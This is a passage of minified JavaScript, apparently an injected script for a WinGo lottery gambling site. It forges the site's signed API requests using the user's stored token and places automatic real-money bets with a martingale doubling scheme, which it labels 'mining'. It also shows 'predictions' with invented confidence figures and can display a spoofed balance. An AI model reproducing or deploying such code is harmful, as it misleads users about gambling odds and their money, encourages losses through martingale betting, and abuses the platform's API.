    ));
}
function nf(n) {
  function c(X, z) {
    return (X + z) | 0;
  }
  function f(X, z) {
    return (X << z) | (X >>> (32 - z));
  }
  function p(X, z, i, y, $, E) {
    return c(f(c(c(z, X), c(y, E)), $), i);
  }
  function v(X, z, i, y, $, E, W) {
    return p((z & i) | (~z & y), X, z, $, E, W);
  }
  function o(X, z, i, y, $, E, W) {
    return p((z & y) | (i & ~y), X, z, $, E, W);
  }
  function t(X, z, i, y, $, E, W) {
    return p(z ^ i ^ y, X, z, $, E, W);
  }
  function l(X, z, i, y, $, E, W) {
    return p(i ^ (z | ~y), X, z, $, E, W);
  }
  function q(X, z) {
    var i = X[0],
      y = X[1],
      $ = X[2],
      E = X[3];
    ((i = v(i, y, $, E, z[0], 7, -680876936)),
      (E = v(E, i, y, $, z[1], 12, -389564586)),
      ($ = v($, E, i, y, z[2], 17, 606105819)),
      (y = v(y, $, E, i, z[3], 22, -1044525330)),
      (i = v(i, y, $, E, z[4], 7, -176418897)),
      (E = v(E, i, y, $, z[5], 12, 1200080426)),
      ($ = v($, E, i, y, z[6], 17, -1473231341)),
      (y = v(y, $, E, i, z[7], 22, -45705983)),
      (i = v(i, y, $, E, z[8], 7, 1770035416)),
      (E = v(E, i, y, $, z[9], 12, -1958414417)),
      ($ = v($, E, i, y, z[10], 17, -42063)),
      (y = v(y, $, E, i, z[11], 22, -1990404162)),
      (i = v(i, y, $, E, z[12], 7, 1804603682)),
      (E = v(E, i, y, $, z[13], 12, -40341101)),
      ($ = v($, E, i, y, z[14], 17, -1502002290)),
      (y = v(y, $, E, i, z[15], 22, 1236535329)),
      (i = o(i, y, $, E, z[1], 5, -165796510)),
      (E = o(E, i, y, $, z[6], 9, -1069501632)),
      ($ = o($, E, i, y, z[11], 14, 643717713)),
      (y = o(y, $, E, i, z[0], 20, -373897302)),
      (i = o(i, y, $, E, z[5], 5, -701558691)),
      (E = o(E, i, y, $, z[10], 9, 38016083)),
      ($ = o($, E, i, y, z[15], 14, -660478335)),
      (y = o(y, $, E, i, z[4], 20, -405537848)),
      (i = o(i, y, $, E, z[9], 5, 568446438)),
      (E = o(E, i, y, $, z[14], 9, -1019803690)),
      ($ = o($, E, i, y, z[3], 14, -187363961)),
      (y = o(y, $, E, i, z[8], 20, 1163531501)),
      (i = o(i, y, $, E, z[13], 5, -1444681467)),
      (E = o(E, i, y, $, z[2], 9, -51403784)),
      ($ = o($, E, i, y, z[7], 14, 1735328473)),
      (y = o(y, $, E, i, z[12], 20, -1926607734)),
      (i = t(i, y, $, E, z[5], 4, -378558)),
      (E = t(E, i, y, $, z[8], 11, -2022574463)),
      ($ = t($, E, i, y, z[11], 16, 1839030562)),
      (y = t(y, $, E, i, z[14], 23, -35309556)),
      (i = t(i, y, $, E, z[1], 4, -1530992060)),
      (E = t(E, i, y, $, z[4], 11, 1272893353)),
      ($ = t($, E, i, y, z[7], 16, -155497632)),
      (y = t(y, $, E, i, z[10], 23, -1094730640)),
      (i = t(i, y, $, E, z[13], 4, 681279174)),
      (E = t(E, i, y, $, z[0], 11, -358537222)),
      ($ = t($, E, i, y, z[3], 16, -722521979)),
      (y = t(y, $, E, i, z[6], 23, 76029189)),
      (i = t(i, y, $, E, z[9], 4, -640364487)),
      (E = t(E, i, y, $, z[12], 11, -421815835)),
      ($ = t($, E, i, y, z[15], 16, 530742520)),
      (y = t(y, $, E, i, z[2], 23, -995338651)),
      (i = l(i, y, $, E, z[0], 6, -198630844)),
      (E = l(E, i, y, $, z[7], 10, 1126891415)),
      ($ = l($, E, i, y, z[14], 15, -1416354905)),
      (y = l(y, $, E, i, z[5], 21, -57434055)),
      (i = l(i, y, $, E, z[12], 6, 1700485571)),
      (E = l(E, i, y, $, z[3], 10, -1894986606)),
      ($ = l($, E, i, y, z[10], 15, -1051523)),
      (y = l(y, $, E, i, z[1], 21, -2054922799)),
      (i = l(i, y, $, E, z[8], 6, 1873313359)),
      (E = l(E, i, y, $, z[15], 10, -30611744)),
      ($ = l($, E, i, y, z[6], 15, -1560198380)),
      (y = l(y, $, E, i, z[13], 21, 1309151649)),
      (i = l(i, y, $, E, z[4], 6, -145523070)),
      (E = l(E, i, y, $, z[11], 10, -1120210379)),
      ($ = l($, E, i, y, z[2], 15, 718787259)),
      (y = l(y, $, E, i, z[9], 21, -343485551)),
      (X[0] = c(i, X[0])),
      (X[1] = c(y, X[1])),
      (X[2] = c($, X[2])),
      (X[3] = c(E, X[3])));
  }
  function Q(X) {
    var z = [],
      i;
    for (i = 0; i < 64; i += 4)
      z[i >> 2] =
        X.charCodeAt(i) +
        (X.charCodeAt(i + 1) << 8) +
        (X.charCodeAt(i + 2) << 16) +
        (X.charCodeAt(i + 3) << 24);
    return z;
  }
  var J = n.length,
    O = [1732584193, -271733879, -1732584194, 271733878],
    Z;
  for (Z = 64; Z <= J; Z += 64) q(O, Q(n.substring(Z - 64, Z)));
  n = n.substring(Z - 64);
  var U = [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0];
  for (Z = 0; Z < n.length; Z++) U[Z >> 2] |= n.charCodeAt(Z) << ((Z % 4) << 3);
  if (((U[Z >> 2] |= 128 << ((Z % 4) << 3)), Z > 55))
    (q(O, U), (U = [0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]));
  ((U[14] = J * 8), q(O, U));
  var w = "";
  for (Z = 0; Z < 4; Z++)
    for (var F = 0; F < 4; F++)
      w +=
        "0123456789abcdef"[(O[Z] >> (F * 8 + 4)) & 15] +
        "0123456789abcdef"[(O[Z] >> (F * 8)) & 15];
  return w.toUpperCase().slice(0, 32);
}
function cf() {
  var n = 100000000000,
    c = 1000000000000,
    f;
  do f = Math.floor(Math.random() * c);
  while (f < n);
  return f;
}
function W0(n) {
  n.random = cf();
  var c = JSON.parse(JSON.stringify(n)),
    f = Object.keys(c)
      .filter(function (v) {
        var o = c[v];
        return o === null || typeof o !== "object";
      })
      .sort(),
    p = {};
  return (
    f.forEach(function (v) {
      if (c[v] !== null && c[v] !== "" && v !== "signature")
        p[v] = c[v] === 0 ? 0 : c[v];
    }),
    (n.signature = nf(JSON.stringify(p))),
    (n.timestamp = Math.floor(Date.now() / 1000)),
    n
  );
}
function ff() {
  try {
    var n = localStorage.getItem("ar_token");
    if (!n) return "";
    var c = JSON.parse(n);
    return typeof c === "string" ? c : c.value || "";
  } catch (f) {
    return localStorage.getItem("ar_token") || "";
  }
}
function pf(n) {
  if (!n) return;
  try {
    localStorage.setItem(
      "ar_token",
      JSON.stringify({
        value: n,
        expires: -1,
      }),
    );
  } catch (c) {}
}
function S0(n, c, f, p) {
  return new Promise(function (v, o) {
    var t = new XMLHttpRequest();
    if ((t.open(n, c, !0), p)) for (var l in p) t.setRequestHeader(l, p[l]);
    ((t.onload = function () {
      if (t.status >= 200 && t.status < 300) {
        var q = t.getResponseHeader("Authorization");
        if (q) pf(q.replace(/^Bearer\s+/i, ""));
        try {
          v(JSON.parse(t.responseText));
        } catch (Q) {
          o(Error("Bad JSON"));
        }
      } else o(Error("HTTP " + t.status));
    }),
      (t.onerror = function () {
        o(Error("Network error"));
      }),
      (t.ontimeout = function () {
        o(Error("Timeout"));
      }),
      (t.timeout = 15000),
      t.send(f || null));
  });
}
function V0(n, c, f) {
  var p = ff(),
    v = c,
    o = {
      Authorization: "Bearer " + p,
      "Content-Type": "application/json",
      Accept: "application/json, text/plain, */*",
    },
    t = null;
  if (n === "GET") {
    var l = new URLSearchParams();
    (Object.keys(f).forEach(function (q) {
      l.set(q, String(f[q]));
    }),
      (v += "?" + l.toString()));
  } else t = JSON.stringify(f);
  return S0(n, v, t, o);
}
async function I1(n, c, f, p) {
  var v = W0({
    gameCode: n,
    issueNumber: c,
    amount: f,
    betMultiple: 1,
    betContent: p,
    language: "en",
  });
  return V0("POST", "/api/Lottery/WinGoBet", v);
}
async function L0() {
  var n = W0({
    language: "en",
  });
  return V0("GET", "/api/Lottery/GetBalance", n);
}
async function D0(n) {
  var c = W0({
    issueNumber: n,
    language: "en",
  });
  return V0("GET", "/api/Lottery/GetWinLossResult", c);
}
async function x1(n) {
  return S0("GET", "/WinGo/" + n + ".json?ts=" + Date.now());
}
async function j1(n) {
  return S0(
    "GET",
    "/WinGo/" + n + "/GetHistoryIssuePage.json?ts=" + Date.now(),
  );
}
var An = "WinGo_30S",
  u1 = "wg_mining_session",
  H0 = "wg_mining_history",
  m1 = [1, 2, 4],
  Tn = 5,
  g1 = 100;
function N(n) {
  return Math.round(n * 100) / 100;
}
var G0 = [],
  P0 = [];
function b1(n) {
  G0.push(n);
}
function h1(n) {
  P0.push(n);
}
function a1() {
  ((G0 = []), (P0 = []));
}
function G(n, c) {
  (console.log("[MINING]", n), G0.forEach((f) => f(n, c)));
}
function k1() {
  P0.forEach((n) => n(B()));
}
function B() {
  try {
    return JSON.parse(localStorage.getItem(u1)) || null;
  } catch (n) {
    return null;
  }
}
function Yn(n) {
  (localStorage.setItem(u1, JSON.stringify(n)), k1());
}
function vf(n, c, f) {
  return {
    active: !0,
    gameCode: An,
    startedAt: Date.now(),
    startBalance: n,
    targetBalance: c,
    stopLoss: f,
    baseUnit: Math.max(1, Math.floor(n * 0.01)),
    martingaleStep: 0,
    lastBetPeriod: "",
    lastBetAmount: 0,
    lastBetSide: "",
    pendingResult: !1,
    stats: {
      rounds: 0,
      wins: 0,
      losses: 0,
      netPL: 0,
    },
  };
}
function lf(n) {
  try {
    var c = K0();
    if ((c.unshift(n), c.length > g1)) c.length = g1;
    localStorage.setItem(H0, JSON.stringify(c));
  } catch (f) {}
}
function K0() {
  try {
    return JSON.parse(localStorage.getItem(H0)) || [];
  } catch (n) {
    return [];
  }
}
function e1() {
  localStorage.removeItem(H0);
}
var x = null,
  k = !1,
  nn = !1,
  zn = 0;
function _1() {
  var n = B();
  return n && n.active;
}
function r1() {
  return B();
}
async function s1(n, c, f) {
  if (nn) return !1;
  var p = B();
  if (p && p.pendingResult) {
    if (
      (G("Previous bet still unverified. Checking result first...", "wait"),
      (nn = !0),
      zn++,
      await cc(p, zn),
      !nn)
    )
      return !1;
  }
  var v = Math.max(1, Math.floor(n * 0.01));
  if (n < v * 7)
    return (
      G("Balance too low. Need at least ₹" + v * 7 + " to start.", "loss"),
      !1
    );
  if (c <= n)
    return (G("Target must be higher than current balance.", "loss"), !1);
  return (
    Yn(vf(n, c, f)),
    (k = !1),
    (nn = !0),
    zn++,
    G(
      "Started mining — ₹" +
        N(n) +
        " → ₹" +
        N(c) +
        (f ? " | Stop below ₹" + N(f) : ""),
      "active",
    ),
    En(zn),
    !0
  );
}
function d1() {
  var n = B();
  if (n && n.pendingResult) {
    ((k = !0), G("Stopping after current round finishes...", "wait"));
    return;
  }
  u("Stopped.");
}
function u(n) {
  if (((nn = !1), (k = !1), x)) (clearTimeout(x), (x = null));
  var c = B();
  if (c)
    ((c.active = !1),
      Yn(c),
      G(
        n +
          " — " +
          c.stats.rounds +
          " rounds, " +
          c.stats.wins +
          "W/" +
          c.stats.losses +
          "L, P&L ₹" +
          N(c.stats.netPL),
        "active",
      ));
  else G(n, "active");
}
function A(n) {
  return n !== zn;
}
async function nc() {
  var n = B();
  if (!n || !n.active) return !1;
  ((nn = !0), (k = !1), zn++);
  var c = zn;
  if (
    (G("Picking up where we left off...", "wait"),
    n.pendingResult && n.lastBetPeriod)
  )
    (G("Checking last bet result...", "wait"), await cc(n, c));
  if (A(c)) return !1;
  if (k) return (u("Stopped."), !1);
  if (((n = B()), n && n.active && nn)) return (En(c), !0);
  return !1;
}
async function cc(n, c) {
  for (var f = 1; f <= Tn; f++) {
    if (A(c)) return;
    try {
      var p = await D0(n.lastBetPeriod);
      if (A(c)) return;
      if (p && p.data && p.data.status !== void 0) {
        fc(n, p.data.status === !0, p.data.winAmount || 0);
        return;
      }
    } catch (v) {}
    if (
      (G("Checking result... attempt " + f + "/" + Tn, "wait"),
      await new Promise(function (v) {
        setTimeout(v, f * 3000);
      }),
      A(c))
    )
      return;
    if (((n = B()), !n || !n.active)) return;
  }
  u(
    "⚠️ Couldn't verify last bet after " +
      Tn +
      " tries. Please check your balance.",
  );
}
function fc(n, c, f) {
  ((n.pendingResult = !1), n.stats.rounds++);
  var p;
  if (c)
    ((p = N(f - n.lastBetAmount)),
      n.stats.wins++,
      (n.stats.netPL = N(n.stats.netPL + p)),
      (n.martingaleStep = 0));
  else
    ((p = -N(n.lastBetAmount)),
      n.stats.losses++,
      (n.stats.netPL = N(n.stats.netPL + p)),
      (n.martingaleStep =
        n.martingaleStep >= m1.length - 1 ? 0 : n.martingaleStep + 1));
  return (
    Yn(n),
    lf({
      sessionId: n.startedAt,
      period: n.lastBetPeriod,
      amount: n.lastBetAmount,
      side: n.lastBetSide,
      result: c ? "win" : "loss",
      net: p,
      time: Date.now(),
    }),
    {
      won: c,
      net: p,
    }
  );
}
async function En(n) {
  if (A(n)) return;
  var c = B();
  if (!c || !c.active) {
    nn = !1;
    return;
  }
  try {
    var f = await x1(An);
    if (A(n)) return;
    var p = Date.now(),
      v = f.current.endTime,
      o = v - p,
      t = f.current.issueNumber;
    if (o < 8000) {
      (G("Round ending soon, waiting for the next one...", "wait"),
        (x = setTimeout(function () {
          En(n);
        }, o + 2000)));
      return;
    }
    var l = o - 8000;
    (G("Next round in " + Math.ceil(l / 1000) + "s...", "wait"),
      (x = setTimeout(function () {
        of(t, v, n);
      }, l)));
  } catch (q) {
    (G("Connection issue, retrying in 5s...", "loss"),
      (x = setTimeout(function () {
        En(n);
      }, 5000)));
  }
}
async function of(n, c, f) {
  if (A(f)) return;
  var p = B();
  if (!p || !p.active) return;
  var v;
  try {
    v = await L0();
  } catch ($) {
    if ((G("Couldn't check balance, skipping this round.", "loss"), !A(f)))
      x = setTimeout(function () {
        En(f);
      }, 5000);
    return;
  }
  if (A(f)) return;
  if (((p = B()), !p || !p.active)) return;
  var o = N(v.data.balance);
  if (
    ((window.__wg_balance = o),
    window.dispatchEvent(
      new CustomEvent("wg-balance", {
        detail: {
          balance: o,
        },
      }),
    ),
    o >= N(p.targetBalance))
  ) {
    u("\uD83C\uDFAF Target reached! ₹" + o);
    return;
  }
  if (p.stopLoss && o <= N(p.stopLoss)) {
    u("\uD83D\uDED1 Balance dropped to ₹" + o + ", stopping.");
    return;
  }
  var t = m1[p.martingaleStep] || 1,
    l = p.baseUnit * t;
  if (o < l) {
    if (p.martingaleStep > 0) {
      var q = p.martingaleStep;
      ((p.martingaleStep = 0),
        (l = p.baseUnit),
        Yn(p),
        G("Can't afford recovery bet, going back to ₹" + l + ".", "wait"));
    }
    if (o < l) {
      u("Not enough balance for the minimum bet (₹" + l + ").");
      return;
    }
  }
  if (p.martingaleStep === 0) {
    var Q = N(p.targetBalance - o);
    if (l > Q && Q >= 1)
      ((l = Math.max(1, Math.ceil(Q / 0.96))),
        G("Almost there — betting ₹" + l + " to finish.", "wait"));
  }
  if (p.stopLoss && N(o - l) < N(p.stopLoss)) {
    u(
      "\uD83D\uDED1 This bet would drop balance below ₹" +
        N(p.stopLoss) +
        ", stopping.",
    );
    return;
  }
  var J = "BigSmall_Big",
    O = "Big",
    Z = 50,
    U = window.__wgSpoofer && window.__wgSpoofer.isVip();
  if (U) {
    var w = window.__wgSpoofer.predictNum(An, n);
    ((O = w >= 5 ? "Big" : "Small"),
      (J = w >= 5 ? "BigSmall_Big" : "BigSmall_Small"));
    var F = window.__wgSpoofer.getSettings();
    Z = F ? F.accuracy : 70;
  } else
    try {
      var X = await j1(An);
      if (A(f)) return;
      if (X && X.data && X.data.list) {
        var z = Gn(X.data.list);
        ((O = z.prediction),
          (Z = z.confidence),
          (J = O === "Big" ? "BigSmall_Big" : "BigSmall_Small"));
      }
    } catch ($) {
      G("Couldn't load history, going with Big.", "wait");
    }
  if (A(f)) return;
  if (((p = B()), !p || !p.active)) return;
  if (k) {
    u("Stopped.");
    return;
  }
  var i =
    p.martingaleStep > 0 ? " (recovery " + (p.martingaleStep + 1) + "/3)" : "";
  (G("⚡ Placing ₹" + l + " on " + O + i + " — " + Z + "% confident", "active"),
    (p.lastBetPeriod = n),
    (p.lastBetAmount = l),
    (p.lastBetSide = J),
    (p.pendingResult = !0),
    Yn(p));
  try {
    var y = await I1(An, n, l, J);
    if (A(f)) return;
    if (y.code !== 0) {
      if (((p = B()), p)) ((p.pendingResult = !1), Yn(p));
      if (
        (G("Bet was rejected" + (y.msg ? ": " + y.msg : "") + ".", "loss"), k)
      ) {
        u("Stopped.");
        return;
      }
      x = setTimeout(function () {
        En(f);
      }, 3000);
      return;
    }
  } catch ($) {
    if (
      (G(
        "Network issue while betting. Will check the result when the round ends.",
        "loss",
      ),
      A(f))
    )
      return;
    if (k) {
      if (
        (G(
          "Stop requested, but last bet is unverified. It will be checked on next start.",
          "wait",
        ),
        (nn = !1),
        (k = !1),
        x)
      )
        (clearTimeout(x), (x = null));
      k1();
      return;
    }
    x = setTimeout(
      function () {
        en(n, 0, f);
      },
      Math.max(c - Date.now() + 3000, 2000),
    );
    return;
  }
  (G("Bet placed ✓ — waiting for result...", "wait"),
    (x = setTimeout(
      function () {
        en(n, 0, f);
      },
      Math.max(c - Date.now() + 3000, 2000),
    )));
}
async function en(n, c, f) {
  if (A(f)) return;
  var p = B();
  if (!p || !p.pendingResult || p.lastBetPeriod !== n) return;
  var v = !1,
    o = 0;
  try {
    var t = await D0(n);
    if (A(f)) return;
    if (t && t.data && t.data.status !== void 0)
      ((v = t.data.status === !0), (o = t.data.winAmount || 0));
    else {
      if (c < Tn) {
        var l = Math.min(3000 * (c + 1), 15000);
        (G("Result not in yet, checking again...", "wait"),
          (x = setTimeout(function () {
            en(n, c + 1, f);
          }, l)));
        return;
      }
      u("⚠️ Couldn't get the result. Please check your balance.");
      return;
    }
  } catch (O) {
    if (A(f)) return;
    if (c < Tn) {
      var l = Math.min(5000 * (c + 1), 15000);
      (G("Error checking result, trying again...", "loss"),
        (x = setTimeout(function () {
          en(n, c + 1, f);
        }, l)));
      return;
    }
    u(
      "⚠️ Couldn't get the result after multiple tries. Please check your balance.",
    );
    return;
  }
  if (((p = B()), !p || !p.pendingResult || p.lastBetPeriod !== n)) return;
  var q = fc(p, v, o);
  if (q.won) G("✅ WON +₹" + q.net + " (payout ₹" + N(o) + ")", "win");
  else if (((p = B()), p.martingaleStep === 0))
    G("❌ Lost ₹" + N(-q.net) + " — resetting to base bet.", "loss");
  else
    G(
      "❌ Lost ₹" +
        N(-q.net) +
        " — doubling next bet (step " +
        (p.martingaleStep + 1) +
        "/3)",
      "loss",
    );
  try {
    var Q = await L0();
    if (A(f)) return;
    var J = N(Q.data.balance);
    ((window.__wg_balance = J),
      window.dispatchEvent(
        new CustomEvent("wg-balance", {
          detail: {
            balance: J,
          },
        }),
      ),
      (p = B()),
      G(
        "\uD83D\uDCB0 Balance: ₹" +
          J +
          " | Profit: ₹" +
          N(p.stats.netPL) +
          " | " +
          p.stats.wins +
          "W/" +
          p.stats.losses +
          "L",
        "active",
      ));
  } catch (O) {}
  if (k) {
    u("Stopped.");
    return;
  }
  En(f);
}
function Fn(n) {
  let c = n.querySelector("#btn-mining-back"),
    f = n.querySelector("#btn-mining-start"),
    p = n.querySelector("#mine-target-goal"),
    v = n.querySelector("#mine-stop-loss"),
    o = n.querySelector("#mine-current-bal"),
    t = n.querySelector("#mine-energy-count"),
    l = n.querySelector("#mine-console"),
    q = n.querySelector("#mining-energy-modal"),
    Q = n.querySelector("#btn-energy-topup"),
    J = n.querySelector("#btn-energy-boost"),
    O = n.querySelector("#btn-energy-close"),
    Z = n.querySelector("#btn-mining-history"),
    U = n.querySelector("#mining-history-modal"),
    w = n.querySelector("#btn-history-close"),
    F = n.querySelector("#btn-history-clear"),
    X = n.querySelector("#mining-history-list"),
    z = 0;
  if (t) t.textContent = z;
  let i = () => {
    let W = window.__wg_balance || 0;
    if (window.__wgSpoofer && window.__wgSpoofer.isVip())
      try {
        let S = JSON.parse(localStorage.getItem("wg_spoof_state"));
        if (S && S.balance !== null) W = S.balance;
      } catch (S) {}
    if (o) o.textContent = "₹" + Number(W).toFixed(2);
  };
  i();
  let y = (W, S) => {
      if (!l) return;
      let V = document.createElement("div");
      ((V.className = "console-line" + (S ? " " + S : "")),
        (V.textContent = "[" + new Date().toLocaleTimeString() + "] " + W),
        l.appendChild(V),
        (l.scrollTop = l.scrollHeight));
    },
    $ = (W) => {
      if (!f) return;
      if (W) ((f.textContent = "Stop Mining"), f.classList.add("active"));
      else
        ((f.textContent = "Start Mining · 1 Energy"),
          f.classList.remove("active"));
    };
  if (
    (a1(),
    b1((W, S) => {
      y(W, S);
    }),
    h1((W) => {
      if ((i(), W && !W.active)) {
        if (($(!1), p)) p.disabled = !1;
        if (v) v.disabled = !1;
      }
    }),
    Fn._onBalance)
  )
    window.removeEventListener("wg-balance", Fn._onBalance);
  if (
    ((Fn._onBalance = () => i()),
    window.addEventListener("wg-balance", Fn._onBalance),
    c)
  )
    c.addEventListener("click", () => {
      let W = n.host;
      if (W && typeof W._setView === "function") W._setView("menu");
    });
  if (J)
    J.addEventListener("click", () => {
      if (((z = 1), t)) t.textContent = z;
      if (q) q.style.display = "none";
      y("Energy recharged — you're good to go.", "win");
    });
  if (Q)
    Q.addEventListener("click", () => {
      y("Paid energy is coming soon. Use the free option for now.", "wait");
    });
  if (O)
    O.addEventListener("click", () => {
      if (q) q.style.display = "none";
    });
  function E() {
    if (!X) return;
    X.innerHTML = "";
    var W = K0();
    W.forEach(function (S) {
      var V = document.createElement("div");
      V.className = "hist-entry";
      var H = S.side === "BigSmall_Big" ? "BIG" : "SML";
      ((V.innerHTML =
        '<span class="hist-side ' +
        S.side +
        '">' +
        H +
        "</span>" +
        '<span class="hist-amt">₹' +
        S.amount +
        '</span><span class="hist-net ' +
        S.result +
        '">' +
        (S.net >= 0 ? "+" : "") +
        "₹" +
        Math.abs(S.net).toFixed(2) +
        '</span><span class="hist-time">' +
        new Date(S.time).toLocaleTimeString() +
        "</span>"),
        X.appendChild(V));
    });
  }
  if (Z)
    Z.addEventListener("click", () => {
      if ((E(), U)) U.style.display = "flex";
    });
  if (w)
    w.addEventListener("click", () => {
      if (U) U.style.display = "none";
    });
  if (F)
    F.addEventListener("click", () => {
      (e1(), E());
    });
  if (f)
    f.addEventListener("click", async () => {
      if (_1()) {
        d1();
        return;
      }
      var W = window.__wg_balance || 0,
        S = parseFloat(p ? p.value : "0") || 0,
        V = parseFloat(v ? v.value : "0") || 0;
      if (S <= W) {
        y("Set a target higher than your current balance.", "loss");
        return;
      }
      if (V && V >= W) {
        y("Stop-loss must be lower than your current balance.", "loss");
        return;
      }
      if (l) l.innerHTML = "";
      if (($(!0), p)) p.disabled = !0;
      if (v) v.disabled = !0;
      var H = await s1(W, S, V);
      if (!H) {
        if (($(!1), p)) p.disabled = !1;
        if (v) v.disabled = !1;
      }
    });
  (async () => {
    var W = await nc();
    if (W) {
      if (($(!0), p)) p.disabled = !0;
      if (v) v.disabled = !0;
      var S = r1();
      if (S) {
        if (p) p.value = S.targetBalance;
        if (v && S.stopLoss) v.value = S.stopLoss;
      }
    }
  })();
}
var vc = "www.8okwin4.com".includes("okwin"),
  lc = "www.8okwin4.com".includes("maanwin"),
  oc = "dwf_special_v1",
  _n = !1,
  On = null,
  e = null;
function yf() {
  return (
    location.hash.includes("/saasLottery/WinGo") ||
    location.pathname.startsWith("/WinGo/")
  );
}
function qf() {
  return !!(
    localStorage.getItem("token") ||
    sessionStorage.getItem("token") ||
    localStorage.getItem("ar_token")
  );
}
function pc() {
  if (_n) return !0;
  if (!qf() || !yf()) return !0;
  try {
    let n = localStorage.getItem(oc);
    return n && Number(n) > Date.now();
  } catch {
    return !1;
  }
}
function N0(n) {
  if (On) On.style.display = "none";
  if (e) e.style.display = "none";
  if (((_n = !0), n))
    try {
      localStorage.setItem(oc, String(Date.now() + 86400000));
    } catch {}
}
function $f() {
  _n = !0;
  let n = vc ? "dwf-light" : lc ? "dwf-maan" : "",
    c = document.createElement("style");
  ((c.textContent = `
.dwf-ov{position:fixed;inset:0;background:rgba(8,8,14,.66);z-index:2147483647;backdrop-filter:blur(6px);-webkit-backdrop-filter:blur(6px);animation:dwfFade .28s ease}
@keyframes dwfFade{from{opacity:0}to{opacity:1}}
.dwf-cd{position:fixed;top:50%;left:50%;transform:translate(-50%,-50%);z-index:2147483647;width:min(316px,calc(100vw - 40px));border-radius:18px;overflow:hidden;font-family:-apple-system,system-ui,'Segoe UI',sans-serif;display:flex;flex-direction:column;background:#141A2E;border:1px solid rgba(255,255,255,.07);box-shadow:0 30px 70px rgba(0,0,0,.55);animation:dwfPop .38s cubic-bezier(.22,1.04,.36,1)}
@keyframes dwfPop{from{opacity:0;transform:translate(-50%,-50%) scale(.94) translateY(10px)}to{opacity:1;transform:translate(-50%,-50%) scale(1) translateY(0)}}
.dwf-cd::before{content:'';position:absolute;top:0;left:0;right:0;height:2px;background:linear-gradient(90deg,transparent 8%,rgba(229,193,90,.85) 50%,transparent 92%)}
.dwf-x{position:absolute;top:11px;right:11px;width:26px;height:26px;border-radius:50%;background:transparent;border:1px solid rgba(255,255,255,.12);color:rgba(255,255,255,.45);font-size:11px;display:flex;align-items:center;justify-content:center;cursor:pointer;z-index:2;transition:background .15s,color .15s;line-height:1}
.dwf-x:active{background:rgba(255,255,255,.1);color:rgba(255,255,255,.8)}
.dwf-hdr{text-align:center;padding:24px 22px 0}
.dwf-eyebrow{display:flex;align-items:center;justify-content:center;gap:10px;font-size:9px;font-weight:700;color:#E5C15A;letter-spacing:2.2px}
.dwf-ttl{margin:11px 0 0;font-size:clamp(16px,5.2vw,19px);font-weight:800;color:#F4F2FA;letter-spacing:-.4px;line-height:1.3;white-space:nowrap}
.dwf-sub{margin-top:5px;font-size:11.5px;color:rgba(244,242,250,.45);font-weight:500;line-height:1.5}
.dwf-strip{margin:16px 18px 0;padding:11px 12px;border-radius:13px;background:rgba(255,255,255,.045);border:1px solid rgba(255,255,255,.05)}
.dwf-balls{display:flex;justify-content:space-between;align-items:center}
.dwf-ball{width:min(22px,6vw);height:auto;aspect-ratio:1;object-fit:contain;filter:drop-shadow(0 2px 5px rgba(0,0,0,.3));animation:dwfBob 3s ease-in-out infinite;flex-shrink:0}
.dwf-ball:nth-child(even){animation-delay:.4s}
.dwf-ball:nth-child(3n+1){animation-delay:.8s}
@keyframes dwfBob{0%,100%{transform:translateY(0)}50%{transform:translateY(-2.5px)}}
.dwf-price{text-align:center;padding:15px 20px 0}
.dwf-price-row{display:flex;align-items:baseline;justify-content:center;gap:9px}
.dwf-old{font-size:13px;color:rgba(244,242,250,.28);text-decoration:line-through;font-weight:600}
.dwf-new{font-size:31px;font-weight:800;color:#F4F2FA;letter-spacing:-.8px;line-height:1}
.dwf-save{font-size:8.5px;font-weight:800;letter-spacing:.8px;color:#E5C15A;border:1px solid rgba(229,193,90,.4);border-radius:4px;padding:2.5px 6px;align-self:center}
.dwf-meta{margin-top:6px;font-size:10px;color:rgba(244,242,250,.32);font-weight:500;letter-spacing:.2px}
.dwf-cta{display:flex;align-items:center;justify-content:center;gap:7px;width:calc(100% - 36px);margin:15px 18px 0;padding:13.5px;border-radius:12px;border:none;background:linear-gradient(135deg,#FFD873 0%,#F5A623 100%);color:#241A05;font-size:13.5px;font-weight:800;cursor:pointer;font-family:inherit;letter-spacing:.1px;box-shadow:0 6px 22px rgba(245,166,35,.28);transition:transform .12s,box-shadow .12s}
.dwf-cta svg{width:14px;height:14px;stroke:currentColor;fill:none;stroke-width:2.5;stroke-linecap:round;stroke-linejoin:round;flex-shrink:0}
.dwf-cta:active{transform:scale(.975);box-shadow:0 3px 12px rgba(245,166,35,.2)}
.dwf-foot{display:flex;align-items:center;justify-content:center;gap:7px;padding:12px 20px 17px}
.dwf-chk{width:16px;height:16px;border-radius:50%;border:1.5px solid rgba(255,255,255,.2);display:flex;align-items:center;justify-content:center;cursor:pointer;flex-shrink:0;transition:background .15s,border-color .15s}
.dwf-chk.on{background:#E5C15A;border-color:#E5C15A}
.dwf-chk-t{font-size:9px;color:#141A2E;opacity:0;transition:opacity .15s;line-height:1;font-weight:800}
.dwf-chk.on .dwf-chk-t{opacity:1}
.dwf-rem{font-size:10.5px;color:rgba(244,242,250,.3);cursor:pointer;user-select:none}

/* okwin — light coral */
.dwf-light .dwf-cd{background:#FFFFFF;border-color:rgba(20,18,31,.06);box-shadow:0 30px 70px rgba(30,15,20,.22)}
.dwf-light .dwf-cd::before{background:linear-gradient(90deg,transparent 8%,rgba(249,89,89,.8) 50%,transparent 92%)}
.dwf-light .dwf-x{border-color:rgba(20,18,31,.12);color:rgba(20,18,31,.35)}
.dwf-light .dwf-x:active{background:rgba(20,18,31,.06);color:rgba(20,18,31,.7)}
.dwf-light .dwf-eyebrow{color:#C08A00}
.dwf-light .dwf-ttl{color:#16121F}
.dwf-light .dwf-sub{color:#8A8494}
.dwf-light .dwf-strip{background:#FAF6F0;border-color:rgba(20,18,31,.05)}
.dwf-light .dwf-ball{filter:drop-shadow(0 2px 4px rgba(0,0,0,.16))}
.dwf-light .dwf-old{color:#C4BFCB}
.dwf-light .dwf-new{color:#16121F}
.dwf-light .dwf-save{color:#E04A4A;border-color:rgba(224,74,74,.35)}
.dwf-light .dwf-meta{color:#A39EAE}
.dwf-light .dwf-cta{background:#F95959;color:#fff;box-shadow:0 6px 22px rgba(249,89,89,.3)}
.dwf-light .dwf-cta:active{box-shadow:0 3px 12px rgba(249,89,89,.22)}
.dwf-light .dwf-chk{border-color:rgba(20,18,31,.18)}
.dwf-light .dwf-chk.on{background:#F95959;border-color:#F95959}
.dwf-light .dwf-chk-t{color:#fff}
